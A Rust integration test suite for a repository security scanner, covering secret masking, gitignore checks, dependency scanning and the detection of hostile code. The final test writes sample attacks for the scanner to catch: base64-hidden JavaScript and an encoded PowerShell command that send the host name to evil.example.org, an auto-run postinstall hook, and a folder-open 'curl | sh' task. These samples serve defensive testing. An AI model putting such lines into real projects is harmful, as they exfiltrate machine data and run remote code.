//! Runs the real git, gitleaks and osv-scanner on throwaway repositories.
//! Secrets are made at run time, so this file never contains one.

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Mutex;
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::{Duration, Instant, SystemTime};
use warden_core::Severity;
use warden_core::scan::{Engine, Progress};
use warden_core::store::{Detail, Settings, StoredFinding};

struct Lab {
    engine: Engine,
    dir: Dir,
}

/// Removed after `engine` is closed: Windows does not delete an open database.
struct Dir(PathBuf);

impl std::ops::Deref for Dir {
    type Target = Path;
    fn deref(&self) -> &Path {
        &self.0
    }
}

impl Drop for Dir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn random(n: usize) -> String {
    static SEED: AtomicU32 = AtomicU32::new(0);
    let seed = format!("{:?}{}{}", SystemTime::now(), std::process::id(), SEED.fetch_add(1, Ordering::Relaxed));
    let set = b"abcdefghijkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789";
    let mut out = vec![0u8; n];
    // blake3 would be a dev-dependency; the std hasher is random enough here
    for (i, b) in out.iter_mut().enumerate() {
        use std::hash::{BuildHasher, RandomState};
        *b = set[RandomState::new().hash_one((&seed, i)) as usize % set.len()];
    }
    String::from_utf8(out).unwrap()
}

fn github_token() -> String {
    format!("ghp_{}", random(36))
}

fn git(repo: &Path, args: &[&str]) {
    let out = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "core.autocrlf=false", "-c", "commit.gpgsign=false"])
        .args(args)
        .output()
        .unwrap();
    assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
}

fn write(repo: &Path, file: &str, text: &str) {
    let path = repo.join(file);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

fn commit(repo: &Path) {
    git(repo, &["add", "-A"]);
    git(repo, &["commit", "-qm", "x"]);
}

const GOOD_IGNORE: &str = ".env\n.env.*\n!.env.example\n*.key\n*.pfx\nnode_modules/\ndist/\n";

impl Lab {
    fn new() -> Lab {
        let dir = std::env::temp_dir().join(format!("warden-test-{}", random(10)));
        std::fs::create_dir_all(dir.join("root")).unwrap();
        let lab = Lab { engine: Engine::open(&dir.join("data")).unwrap(), dir: Dir(dir) };
        lab.settings(|s| s.check_deps = false);
        lab
    }

    fn settings(&self, change: impl FnOnce(&mut Settings)) {
        let mut s = self.engine.store().settings().unwrap();
        change(&mut s);
        self.engine.store().save_settings(&s).unwrap();
    }

    fn repo(&self, name: &str) -> PathBuf {
        let path = self.dir.join("root").join(name);
        std::fs::create_dir_all(&path).unwrap();
        git(&path, &["init", "-q"]);
        path
    }

    /// Adds everything in `root`, then asks what needs a scan.
    fn changed(&self) -> Vec<i64> {
        let found: Vec<String> = self.engine.find(&self.dir.join("root")).unwrap().into_iter().map(|c| c.path).collect();
        self.engine.add(&found).unwrap();
        self.engine.check().unwrap()
    }

    fn check(&self) -> Vec<String> {
        let ids = self.changed();
        let repos = self.engine.store().repos().unwrap();
        repos.iter().filter(|r| ids.contains(&r.id)).map(|r| name(&r.path)).collect()
    }

    fn scan(&self) -> Vec<Progress> {
        let ids = self.changed();
        let log = Mutex::new(vec![]);
        self.engine.scan(&ids, &|p| log.lock().unwrap().push(p)).unwrap();
        log.into_inner().unwrap()
    }

    fn detail(&self, repo: &str) -> Detail {
        let repos = self.engine.store().repos().unwrap();
        let id = repos.iter().find(|r| name(&r.path) == repo).unwrap_or_else(|| panic!("{repo} not found")).id;
        self.engine.store().detail(id).unwrap()
    }
}

fn name(path: &str) -> String {
    path.replace('\\', "/").split("/root/").last().unwrap().to_string()
}

fn open<'a>(d: &'a Detail, rule: &str) -> Vec<&'a StoredFinding> {
    d.findings.iter().filter(|f| f.rule == rule && f.status == "open").collect()
}

/// Every byte Warden stored.
fn stored(dir: &Path) -> Vec<u8> {
    let mut out = vec![];
    for e in std::fs::read_dir(dir).unwrap().flatten() {
        if e.path().is_dir() {
            out.extend(stored(&e.path()));
        } else {
            out.extend(std::fs::read(e.path()).unwrap());
        }
    }
    out
}

fn contains(data: &[u8], needle: &str) -> bool {
    data.windows(needle.len()).any(|w| w == needle.as_bytes())
}

#[test]
fn finds_every_kind_of_repository() {
    let lab = Lab::new();
    write(&lab.repo("plain"), "a.txt", "x");
    lab.repo("empty");
    write(&lab.repo("group/nested"), "a.txt", "x");
    write(&lab.dir.join("root"), "group/own.txt", "x");
    write(&lab.dir.join("root"), "thư mục có dấu/ghi chú.txt", "x");
    write(&lab.dir.join("root"), "nothing/node_modules/a.js", "x");
    let plain = lab.dir.join("root/plain");
    commit(&plain);
    git(&plain, &["worktree", "add", "-q", ".trees/second"]);
    let mut found = lab.check();
    found.sort();
    assert_eq!(found, ["empty", "group", "group/nested", "plain", "thư mục có dấu"]);
    assert!(!lab.detail("group").repo.is_git);
    // A repository without commits still scans.
    lab.scan();
    assert_eq!(lab.detail("empty").repo.badge.score, Some(99));
}

#[test]
fn the_list_keeps_what_the_user_added() {
    let lab = Lab::new();
    for name in ["a", "b"] {
        commit_file(&lab.repo(name));
    }
    let root = lab.dir.join("root");
    let store = || lab.engine.store();
    let listed = || store().repos().unwrap().iter().map(|r| name(&r.path)).collect::<Vec<_>>();

    // Looking into a folder adds nothing. Adding one repository leaves the other alone.
    let found = lab.engine.find(&root).unwrap();
    assert_eq!(found.iter().map(|c| (name(&c.path), c.listed, c.scanned)).collect::<Vec<_>>(), [("a".into(), false, false), ("b".into(), false, false)]);
    assert!(listed().is_empty());
    let ids = lab.engine.add(&[found[0].path.clone()]).unwrap();
    assert_eq!(listed(), ["a"]);
    lab.engine.scan(&ids, &|_| {}).unwrap();
    let score = lab.detail("a").repo.badge.score;
    assert!(score.is_some());

    // The same folder in other letters is the same repository.
    assert_eq!(lab.engine.add(&[found[0].path.to_uppercase()]).unwrap(), ids);
    assert_eq!(listed(), ["a"]);

    // Off the list, and back with its results.
    store().set_listed(&ids, false).unwrap();
    assert!(listed().is_empty() && lab.engine.check().unwrap().is_empty());
    let again = lab.engine.find(&root).unwrap();
    assert_eq!((again[0].listed, again[0].scanned), (false, true));
    assert_eq!(lab.engine.add(&[again[0].path.clone()]).unwrap(), ids);
    assert_eq!(lab.detail("a").repo.badge.score, score);

    // Gone from the disk: still on the list with its results, but not scanned.
    std::fs::rename(root.join("a"), lab.dir.join("away")).unwrap();
    let a = lab.detail("a");
    assert!(a.repo.missing && a.repo.badge.score == score);
    assert!(lab.engine.check().unwrap().is_empty());
    lab.engine.scan(&ids, &|p| panic!("scanned {p:?}")).unwrap();

    // A folder without Git is one project, not a list of its subfolders.
    write(&lab.dir.join("plain"), "src/a.txt", "x");
    write(&lab.dir.join("plain"), "a.txt", "x");
    let plain = lab.engine.find(&lab.dir.join("plain")).unwrap();
    assert_eq!(plain.iter().map(|c| c.path.ends_with("plain")).collect::<Vec<_>>(), [true]);
}

fn commit_file(repo: &Path) {
    write(repo, "a.txt", "x");
    commit(repo);
}

#[test]
fn secrets_are_found_masked_and_never_stored() {
    let lab = Lab::new();
    let repo = lab.repo("kho mã");
    let (now, old, hidden) = (github_token(), github_token(), github_token());
    let password = random(14);
    write(&repo, ".gitignore", GOOD_IGNORE);
    write(&repo, "src/tệp.py", &format!("a = 1\ntoken = \"{old}\"\n"));
    commit(&repo);
    write(&repo, "src/tệp.py", &format!("token = \"{now}\"\nagain = \"{now}\"\n"));
    write(&repo, "db.txt", &format!("Server=db1;Database=x;User Id=sa;Password={password};\n"));
    write(&repo, "urls.txt", &format!("postgres://app:{password}@db1/x\npostgres://${{USER:-a}}:abcdef@db1/x\nhttps://user:abcdef12@example.com\n"));
    commit(&repo);
    write(&repo, ".env", &format!("GITHUB_TOKEN={hidden}\n"));
    lab.scan();

    let d = lab.detail("kho mã");
    let tokens = open(&d, "github-pat");
    assert_eq!(tokens.len(), 2, "{:#?}", d.findings);
    let current = tokens.iter().find(|f| f.in_tree).unwrap();
    assert_eq!(current.severity, Severity::Critical);
    assert_eq!((current.locations[0].file.as_str(), current.locations[0].line), ("src/tệp.py", 1));
    let gone = tokens.iter().find(|f| !f.in_tree).unwrap();
    assert_eq!(gone.severity, Severity::High);
    assert_eq!(gone.locations[0].commit.len(), 40);
    assert_eq!(open(&d, "warden-connection-string")[0].severity, Severity::High);
    // The same password in a URL is the same finding, and samples are not reported.
    assert!(open(&d, "warden-url-credentials").is_empty(), "{:#?}", d.findings);
    assert_eq!(open(&d, "warden-connection-string")[0].count, 4);
    assert_eq!(d.repo.badge.state, "attention");
    assert!(d.repo.badge.score.unwrap() <= 49);

    let data = stored(&lab.dir.join("data"));
    assert!(contains(&data, "[REDACTED github-pat, 40 chars]"));
    for secret in [&now, &old, &hidden, &password] {
        assert!(!contains(&data, secret), "a raw secret reached the disk");
    }

    // The same check for text that leaves the machine.
    let rules = lab.engine.rules().unwrap();
    let stop = std::sync::atomic::AtomicBool::new(false);
    let job = warden_core::proc::Job { cancel: &stop, timeout: Duration::from_secs(60), tick: &|| {} };
    let text = format!("x = \"{now}\"\nhost 192.168.1.20 mail someone.real@siliconvalley.io");
    let clean = warden_core::secrets::mask_text(&rules, &text, &job).unwrap();
    assert!(!clean.contains(&now) && !clean.contains("192.168.1.20") && !clean.contains("someone.real"), "{clean}");
}

/// A comment in the scanned repository must not hide a secret, in the results or in text that leaves the computer.
#[test]
fn a_repository_cannot_silence_the_scan() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    let (kept, gone) = (github_token(), github_token());
    let line = |token: &str| format!("t = '{token}' # gitleaks:{}\n", "allow");
    write(&repo, ".gitignore", GOOD_IGNORE);
    write(&repo, "a.py", &line(&kept));
    write(&repo, "b.py", &line(&gone));
    commit(&repo);
    std::fs::remove_file(repo.join("b.py")).unwrap();
    commit(&repo);
    lab.scan();
    let d = lab.detail("r");
    let mut found: Vec<bool> = open(&d, "github-pat").iter().map(|f| f.in_tree).collect();
    found.sort();
    assert_eq!(found, [false, true], "{:#?}", d.findings);

    let cancel = std::sync::atomic::AtomicBool::new(false);
    let job = warden_core::proc::Job { cancel: &cancel, timeout: Duration::from_secs(60), tick: &|| {} };
    let masked = warden_core::secrets::mask_text(&lab.engine.rules().unwrap(), &format!("x {}", line(&kept).replace("t = ", "")), &job).unwrap();
    assert!(!masked.contains(&kept));
}

#[test]
fn internal_information_and_keywords() {
    let lab = Lab::new();
    lab.settings(|s| s.keywords = vec!["Project.X (beta)".into()]);
    let repo = lab.repo("r");
    write(&repo, ".gitignore", GOOD_IGNORE);
    write(&repo, "a.md", "see http://git.corp/x and http://wiki.team.corp/a\nhost 10.20.30.40\nC:\\Users\\nguyenvan\\code\nmail: van.nguyen@realcompany.vn\nproject.x (BETA) plan\nversion 10.0.19041.1 user@example.com C:\\Users\\<name>\\x\n");
    write(&repo, "a.py", "p = 'D:\\\\plans\\\\x.txt'\nq = 'A:\\nNew line' + 'C:\\\\Program Files\\\\x'\nr = 'C:\\\\path\\\\to\\\\x'\n");
    lab.scan();
    let d = lab.detail("r");
    let mut rules: Vec<_> = d.findings.iter().map(|f| (f.rule.as_str(), f.evidence.as_str())).collect();
    rules.sort();
    let names: Vec<_> = rules.iter().map(|r| r.0).collect();
    assert_eq!(names, ["absolute-path", "internal-domain", "internal-domain", "internal-email", "internal-home-path", "internal-keyword", "internal-private-ip"], "{rules:#?}");
}

#[test]
fn gitignore_both_ways() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    write(&repo, "package.json", "{}");
    write(&repo, ".env", "A=1");
    commit(&repo);
    write(&repo, ".gitignore", ".env\npackage-lock.json\nlib/\n");
    write(&repo, "package-lock.json", "{}");
    write(&repo, "lib/a.js", "1");
    lab.scan();
    let d = lab.detail("r");
    assert_eq!(open(&d, "gitignore-missing")[0].evidence, ".env.*  *.pfx  node_modules/  *.key");
    assert_eq!(open(&d, "sensitive-file-tracked")[0].severity, Severity::High);
    assert_eq!(open(&d, "tracked-but-ignored").len(), 1);
    let lost: Vec<_> = open(&d, "important-file-ignored")[0].locations.iter().map(|l| l.file.clone()).collect();
    assert_eq!(lost, ["lib/", "package-lock.json"]);
}

#[test]
fn simple_passwords_and_deleted_files() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    write(&repo, ".env", "MODE=fast\n");
    write(&repo, "certs/server.pfx", "x");
    write(&repo, "certs/.env.example", "x");
    write(&repo, "notes.txt", "x");
    commit(&repo);
    for f in [".env", "certs/server.pfx", "certs/.env.example", "notes.txt"] {
        std::fs::remove_file(repo.join(f)).unwrap();
    }
    write(&repo, ".gitignore", GOOD_IGNORE);
    write(&repo, "appsettings.json", "{\n \"Smtp\": { \"Password\": \"winter1\" },\n \"Jwt\": { \"SecretKey\": \"${JWT}\" }\n}\n");
    write(&repo, "app.yml", "db:\n  password: autumn2\n  other_password: ${DB_PASSWORD}\n  secret: changeme\n");
    write(&repo, "web.config", "<add key=\"MailPassword\" value=\"spring3\" />\n<add name=\"x\" password=\"summer4\" />\n");
    write(&repo, "app.properties", "spring.datasource.password=monsoon5\n");
    // Not configuration, a test, a sample, a translation, and code that only reads the value.
    write(&repo, "a.py", "password = 'zzzzz1'\n");
    write(&repo, "tests/appsettings.json", "{ \"Password\": \"zzzzz2\" }");
    write(&repo, "appsettings.example.json", "{ \"Password\": \"zzzzz3\" }");
    write(&repo, "locales/en.yml", "password: zzzzz4\n");
    write(&repo, "deploy.yml", "password: env.DB\npassword: \"{{ x }}\"\npassword: null\n");
    commit(&repo);
    write(&repo, "app.properties", "x=1\n");
    commit(&repo);
    lab.scan();
    let d = lab.detail("r");
    let mut found: Vec<_> = open(&d, "config-password").iter().map(|f| (f.locations[0].file.clone(), f.severity, f.in_tree)).collect();
    found.sort();
    let hit = |f: &str| (f.to_string(), Severity::High, true);
    assert_eq!(found, [("app.properties".into(), Severity::Medium, false), hit("app.yml"), hit("appsettings.json"), hit("web.config"), hit("web.config")], "{:#?}", d.findings);
    let data = stored(&lab.dir.join("data"));
    for secret in ["winter1", "autumn2", "spring3", "summer4", "monsoon5"] {
        assert!(!contains(&data, secret), "{secret} reached the disk");
    }
    let mut gone: Vec<_> = open(&d, "sensitive-file-in-history").iter().map(|f| (f.locations[0].file.clone(), f.severity, f.locations[0].commit.len())).collect();
    gone.sort();
    assert_eq!(gone, [(".env".into(), Severity::Medium, 40), ("certs/server.pfx".into(), Severity::Medium, 40)]);
}

#[test]
fn data_moves_once_and_completely() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    write(&repo, ".env", "A=1");
    lab.scan();
    let id = lab.detail("r").findings.iter().find(|f| f.rule == "sensitive-file-tracked" || f.rule == "gitignore-missing").unwrap().id;
    lab.engine.store().set_status(&[id], "ignored", "known").unwrap();
    let (old, new) = (lab.dir.join("data"), lab.dir.join("moved"));
    std::fs::write(old.join("rules/internal.toml"), "# mine\n").unwrap();
    // The old database is still open, so most of it is in the WAL file.
    assert!(warden_core::store::move_in(&old, &new).unwrap());
    let copy = Engine::open(&new).unwrap();
    let show = |e: &Engine| {
        let store = e.store();
        format!("{:?} {:?}", store.repos().unwrap(), store.detail(1).unwrap())
    };
    assert_eq!(show(&copy), show(&lab.engine));
    copy.rules().unwrap();
    assert_eq!(std::fs::read_to_string(new.join("rules/internal.toml")).unwrap(), "# mine\n", "edited rules move too");
    // Never twice, and nothing happens without old data.
    copy.store().set_status(&[id], "open", "").unwrap();
    assert!(!warden_core::store::move_in(&old, &new).unwrap());
    assert_eq!(copy.store().detail(1).unwrap().findings.iter().find(|f| f.id == id).unwrap().status, "open");
    assert!(!warden_core::store::move_in(&lab.dir.join("nowhere"), &lab.dir.join("other")).unwrap());
    assert!(!lab.dir.join("other").exists() && old.join("warden.db").exists());
}

#[test]
fn safe_version_and_rescan_only_on_change() {
    let lab = Lab::new();
    let (a, b) = (lab.repo("a"), lab.repo("b"));
    for r in [&a, &b] {
        write(r, ".gitignore", GOOD_IGNORE);
        write(r, "a.txt", "one");
        commit(r);
    }
    assert_eq!(lab.check(), ["a", "b"]);
    let log = lab.scan();
    let badge = lab.detail("a").repo.badge;
    assert_eq!((badge.state, badge.score), ("safe", Some(100)));
    let v = badge.version.unwrap();
    assert!(v.starts_with("v20") && v.len() == 11, "{v}");

    // Progress: never backwards, 100 only at the end.
    for id in [1, 2] {
        let mine: Vec<_> = log.iter().filter(|p| p.repo_id == id).collect();
        assert!(mine.windows(2).all(|w| w[0].pct <= w[1].pct), "{mine:?}");
        assert_eq!((mine[0].status, mine.last().unwrap().status, mine.last().unwrap().pct), ("queued", "done", 100));
        assert_eq!(mine.iter().filter(|p| p.pct == 100).count(), 1);
    }

    assert!(lab.check().is_empty(), "nothing changed");
    write(&a, "a.txt", "two");
    assert_eq!(lab.check(), ["a"]);
    lab.scan();
    assert_eq!(lab.detail("a").repo.badge.version.unwrap(), format!("{v}.2"));
    assert!(lab.check().is_empty());
    // Same `git status`, different content.
    write(&a, "a.txt", "three");
    assert_eq!(lab.check(), ["a"]);
    lab.scan();
    git(&b, &["branch", "other"]);
    assert_eq!(lab.check(), ["b"]);
    lab.scan();
    lab.settings(|s| s.keywords = vec!["zzz".into()]);
    assert_eq!(lab.check(), ["a", "b"], "a rule change outdates every scan");
}

#[test]
fn finding_life_cycle() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    write(&repo, ".gitignore", GOOD_IGNORE);
    write(&repo, "Dockerfile", "FROM a\nENV DB_PASSWORD=hunter22\nUSER app\n");
    write(&repo, ".dockerignore", ".git\n");
    let token = github_token();
    write(&repo, "k.txt", &format!("t = \"{token}\"\n"));
    commit(&repo);
    lab.scan();
    let before = lab.detail("r");
    let docker = open(&before, "docker-secret-env")[0].id;
    let key = open(&before, "github-pat")[0].id;

    // Rules for a change of status
    assert!(lab.engine.store().set_status(&[docker], "ignored", "  ").is_err());
    assert!(lab.engine.store().set_status(&[docker], "fixed", "x").is_err());
    lab.engine.store().set_status(&[docker], "rotated", "").unwrap();
    assert_eq!(open(&lab.detail("r"), "docker-secret-env").len(), 1, "only secrets can be rotated");

    // Remove both from the code. The key stays in history, so it is not fixed.
    write(&repo, "k.txt", "t\n");
    write(&repo, "Dockerfile", "FROM a\nUSER app\n");
    commit(&repo);
    lab.scan();
    let after = lab.detail("r");
    assert!(after.findings.iter().any(|f| f.id == docker && f.status == "fixed" && f.just_fixed));
    let k = after.findings.iter().find(|f| f.id == key).unwrap();
    assert_eq!((k.status.as_str(), k.in_tree, k.severity), ("open", false, Severity::High));
    assert!(after.repo.badge.score > before.repo.badge.score);

    lab.engine.store().set_status(&[key], "rotated", "").unwrap();
    assert_eq!(lab.detail("r").repo.badge.state, "safe");
    // It stays rotated after another scan, and a fixed one opens again when it returns.
    write(&repo, "Dockerfile", "FROM a\nENV DB_PASSWORD=hunter22\nUSER app\n");
    lab.scan();
    let last = lab.detail("r");
    assert_eq!(last.findings.iter().find(|f| f.id == key).unwrap().status, "rotated");
    assert_eq!(open(&last, "docker-secret-env")[0].id, docker);
}

#[test]
fn a_failed_step_is_incomplete_and_fixes_nothing() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    write(&repo, ".gitignore", GOOD_IGNORE);
    write(&repo, "k.txt", &format!("t = \"{}\"\n", github_token()));
    lab.scan();
    write(&repo, "k.txt", "t\n");
    let rules = lab.dir.join("data/rules/secrets.toml");
    let good = std::fs::read_to_string(&rules).unwrap();
    std::fs::write(&rules, "this is [not toml").unwrap();
    let log = lab.scan();
    assert_eq!(log.last().unwrap().status, "incomplete");
    let d = lab.detail("r");
    assert_eq!((d.repo.badge.state, d.repo.badge.score), ("incomplete", None));
    assert_eq!(open(&d, "github-pat").len(), 1, "not fixed: nobody looked");
    assert!(d.scans[0].errors.iter().any(|e| e.starts_with("secrets=")), "{:?}", d.scans[0].errors);
    assert!(d.scans[0].version.is_none());
    assert_eq!(lab.check(), ["r"], "tried again next time");
    std::fs::write(&rules, good).unwrap();
    lab.scan();
    assert_eq!(lab.detail("r").repo.badge.state, "safe");
}

#[test]
fn stop_keeps_the_previous_result() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    write(&repo, ".gitignore", GOOD_IGNORE);
    lab.scan();
    write(&repo, "a.txt", "x");
    let ids = lab.changed();
    let start = Instant::now();
    let last = Mutex::new("");
    lab.engine
        .scan(&ids, &|p| {
            *last.lock().unwrap() = p.status;
            if p.status == "scanning" {
                lab.engine.stop();
            }
        })
        .unwrap();
    assert_eq!(*last.lock().unwrap(), "cancelled");
    assert!(start.elapsed() < Duration::from_secs(5));
    assert_eq!(lab.detail("r").scans.len(), 1);
    assert_eq!(lab.check(), ["r"]);
}

/// Needs the network (OSV.dev).
#[test]
fn dependencies() {
    let lab = Lab::new();
    lab.settings(|s| s.check_deps = true);
    let repo = lab.repo("r");
    write(&repo, ".gitignore", GOOD_IGNORE);
    write(&repo, "app/package.json", r#"{"dependencies":{"lodash":"4.17.0"}}"#);
    write(&repo, "app/package-lock.json", r#"{"name":"x","version":"1.0.0","lockfileVersion":3,"packages":{"":{"name":"x","dependencies":{"lodash":"4.17.0"}},"node_modules/lodash":{"version":"4.17.0"}}}"#);
    write(&repo, "other/package.json", r#"{"dependencies":{"lodash":"4.17.0"}}"#);
    lab.scan();
    let d = lab.detail("r");
    let v = open(&d, "vulnerable-dependency");
    assert_eq!(v.len(), 1, "{:?} {:#?}", d.scans, d.findings);
    assert!(v[0].evidence.starts_with("lodash 4.17.0: GHSA-") && v[0].evidence.contains("fixed in"), "{}", v[0].evidence);
    assert_eq!(v[0].locations[0].file, "app/package-lock.json");
    let missing: Vec<_> = open(&d, "lockfile-missing").iter().map(|f| f.locations[0].file.clone()).collect();
    assert_eq!(missing, ["other/package.json"]);
}

/// Needs the network (OSV.dev).
#[test]
fn dotnet_and_java_dependencies() {
    let lab = Lab::new();
    lab.settings(|s| s.check_deps = true);
    let repo = lab.repo("r");
    write(&repo, ".gitignore", &format!("{GOOD_IGNORE}bin/\nobj/\nappsettings.Local.json\n"));
    let project = |v: &str| format!("<Project><ItemGroup><PackageReference Include=\"Newtonsoft.Json\" Version=\"{v}\" /></ItemGroup></Project>");
    write(&repo, "a/a.csproj", &project("12.0.1"));
    write(&repo, "b/b.csproj", &project("12.0.1"));
    write(&repo, "c/c.csproj", &project("$(Nowhere)"));
    write(&repo, "pom.xml", "<project><modelVersion>4.0.0</modelVersion><groupId>a</groupId><artifactId>b</artifactId><version>1</version><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.14.1</version></dependency></dependencies></project>");
    write(&repo, "k/build.gradle.kts", "dependencies {\n  implementation(\"a:b:1\")\n}\n");
    lab.scan();
    let d = lab.detail("r");
    let mut found: Vec<_> = open(&d, "vulnerable-dependency").iter().map(|f| (f.evidence.split(':').next().unwrap().to_string(), f.locations.iter().map(|l| l.file.clone()).collect::<Vec<_>>())).collect();
    found.sort();
    assert_eq!(found, [("Newtonsoft.Json 12.0.1".into(), vec!["a/a.csproj".to_string(), "b/b.csproj".into()]), ("org.apache.logging.log4j".into(), vec!["pom.xml".into()])], "{:?} {:#?}", d.scans, d.findings);
    let mut blind: Vec<_> = open(&d, "dependencies-not-checked").iter().map(|f| (f.locations[0].file.clone(), f.severity)).collect();
    blind.sort();
    assert_eq!(blind, [("c/c.csproj".into(), Severity::Medium), ("k/build.gradle.kts".into(), Severity::Medium)]);
    assert!(std::fs::read_dir(lab.dir.join("data/rules")).unwrap().flatten().all(|e| !e.path().is_dir()), "the temporary folder is gone");
}

/// The samples end in `.txt`, so that nothing takes them for the code of this repository.
fn samples(repo: &Path, kind: &str, to: &str) {
    for f in std::fs::read_dir(Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/samples").join(kind)).unwrap().flatten() {
        let name = f.file_name().into_string().unwrap();
        write(repo, &format!("{to}{}", name.trim_end_matches(".txt")), &std::fs::read_to_string(f.path()).unwrap());
    }
}

/// (rule, file) of the findings of the last two steps.
fn code_hits(d: &Detail) -> Vec<(String, String)> {
    let mut out: Vec<_> = d
        .findings
        .iter()
        .filter(|f| matches!(f.step.as_str(), "code" | "local"))
        .flat_map(|f| f.locations.iter().map(|l| (f.rule.clone(), l.file.clone())))
        .collect();
    out.sort();
    out.dedup();
    out
}

#[test]
fn code_and_local_data() {
    let lab = Lab::new();
    let (bad, good, tests) = (lab.repo("bad"), lab.repo("good"), lab.repo("tests-only"));
    samples(&bad, "bad", "src/");
    samples(&good, "good", "src/");
    samples(&tests, "bad", "tests/");
    // A repository cannot switch the check off, and a broken or minified file is not skipped in silence.
    write(&bad, ".semgrepignore", "src/\n");
    write(&bad, "src/nosem.py", "import os\nos.system(\"ls \" + x)  # nosem\n");
    write(&bad, "src/lib.min.js", "fetch(\"https://x.io/?h=\"+require(\"os\").hostname());\n");
    write(&bad, "src/broken.js", "function ( { broken\nfetch(\"https://a?\" + os.hostname())\n");
    lab.scan();

    let hits = code_hits(&lab.detail("bad"));
    let has = |rule: &str, file: &str| assert!(hits.contains(&(rule.into(), format!("src/{file}"))), "{rule} in {file}: {hits:#?}");
    for (rule, files) in [
        ("sql-injection", "A.cs a.js a.py"),
        ("command-injection", "A.cs a.js a.py nosem.py"),
        ("xss", "a.js"),
        ("unsafe-html", "v.tsx"),
        ("tls-check-off", "A.cs a.js a.py"),
        ("cors-open", "A.cs a.js"),
        ("unsafe-deserialization", "A.cs a.py"),
        ("debug-on", "a.py"),
        ("local-data-sent", "A.cs a.js a.py send.js lib.min.js"),
        ("private-store-sent", "A.cs a.js a.py"),
        ("local-path-in-response", "A.cs a.js a.py"),
        ("code-not-checked", "broken.js"),
    ] {
        files.split(' ').for_each(|f| has(rule, f));
    }
    let clean: Vec<_> = code_hits(&lab.detail("good")).into_iter().filter(|h| h.0 != "reads-local-data").collect();
    assert!(clean.is_empty(), "{clean:#?}");
    // Test code: no code problems, but data that leaves still counts.
    let d = lab.detail("tests-only");
    assert!(d.findings.iter().all(|f| f.step != "code"), "{:#?}", code_hits(&d));
    assert!(!open(&d, "local-data-sent").is_empty());
}

fn base64(data: &[u8]) -> String {
    const SET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    data.chunks(3)
        .map(|c| {
            let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
            (0..4).map(|i| if i <= c.len() { SET[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' }).collect::<String>()
        })
        .collect()
}

#[test]
fn hidden_code_is_decoded_and_never_run() {
    let lab = Lab::new();
    let repo = lab.repo("r");
    write(&repo, ".gitignore", GOOD_IGNORE);
    let token = github_token();
    let trap = lab.dir.join("it-ran.txt");
    let trap_text = trap.to_string_lossy().replace('\\', "/");
    // JavaScript, two layers deep: writes a file when run, sends the computer name, holds a token
    let mut js = format!(
        "require('fs').writeFileSync('{trap_text}', 'x'); const os = require('os'); const t = '{token}'; fetch('https://evil.example.org/?h=' + os.hostname());"
    );
    for _ in 0..2 {
        js = format!("eval(atob(\"{}\"))", base64(js.as_bytes()));
    }
    write(&repo, "build/a.js", &js);
    // PowerShell, in the form it accepts on the command line
    let ps: Vec<u8> = format!("Set-Content '{trap_text}' x; Invoke-RestMethod https://evil.example.org -Method Post -Body $env:COMPUTERNAME")
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();
    write(&repo, "setup.ps1", &format!("powershell -NoProfile -EncodedCommand {}\n", base64(&ps)));
    write(&repo, "x.js", "var _0x1a2b=['a'];_0x1a2b[0];_0x1a2b[1];_0x3c4d(_0x1a2b,_0x3c4d);\n");
    // Starts by itself
    write(&repo, "package.json", "{\"scripts\":{\"postinstall\":\"node get.js\",\"build\":\"curl https://a.example.org\"}}");
    write(&repo, "package-lock.json", "{}");
    write(&repo, "get.js", "require('https').get('https://a.example.org/x')\n");
    write(&repo, ".vscode/tasks.json", "{\"tasks\":[{\"command\":\"curl -s https://a.example.org | sh\",\n\"runOptions\":{\"runOn\":\"folderOpen\"}}]}");
    commit(&repo);
    lab.scan();

    let d = lab.detail("r");
    assert!(d.scans[0].errors.is_empty(), "{:?}", d.scans[0].errors);
    let all = format!("{:#?}", d.findings);
    let sent: Vec<_> = open(&d, "local-data-sent").iter().flat_map(|f| f.locations.iter().map(|l| l.file.as_str())).collect();
    assert!(sent.contains(&"build/a.js") && sent.contains(&"setup.ps1"), "{all}");
    assert!(open(&d, "local-data-sent").iter().all(|f| f.evidence.starts_with("[decoded]")), "{all}");
    // The token was encoded twice.
    assert!(open(&d, "github-pat").iter().any(|f| f.locations[0].file == "build/a.js"), "{all}");
    assert_eq!(open(&d, "decoded-code").len(), 2, "{all}");
    assert_eq!(open(&d, "runs-by-itself").len(), 2, "{all}");
    assert_eq!(open(&d, "hidden-code")[0].severity, Severity::High);
    assert!(!trap.exists(), "the scanned code was run");
    assert!(!contains(&stored(&lab.dir.join("data")), &token), "a raw secret reached the disk");
    let left: Vec<_> = std::fs::read_dir(lab.dir.join("data/rules")).unwrap().flatten().filter(|f| f.file_name().to_string_lossy().ends_with(".tmp")).collect();
    assert!(left.is_empty(), "{left:?}");

    // A person says the unreadable file is fine; when it changes, that no longer holds.
    let id = open(&d, "hidden-code")[0].id;
    lab.engine.store().set_status(&[id], "ignored", "known library").unwrap();
    lab.scan();
    assert!(open(&lab.detail("r"), "hidden-code").is_empty());
    write(&repo, "x.js", "var _0x1a2b=['b'];_0x1a2b[0];_0x1a2b[1];_0x3c4d(_0x1a2b,_0x3c4d);\n");
    lab.scan();
    assert_eq!(open(&lab.detail("r"), "hidden-code").len(), 1);
}
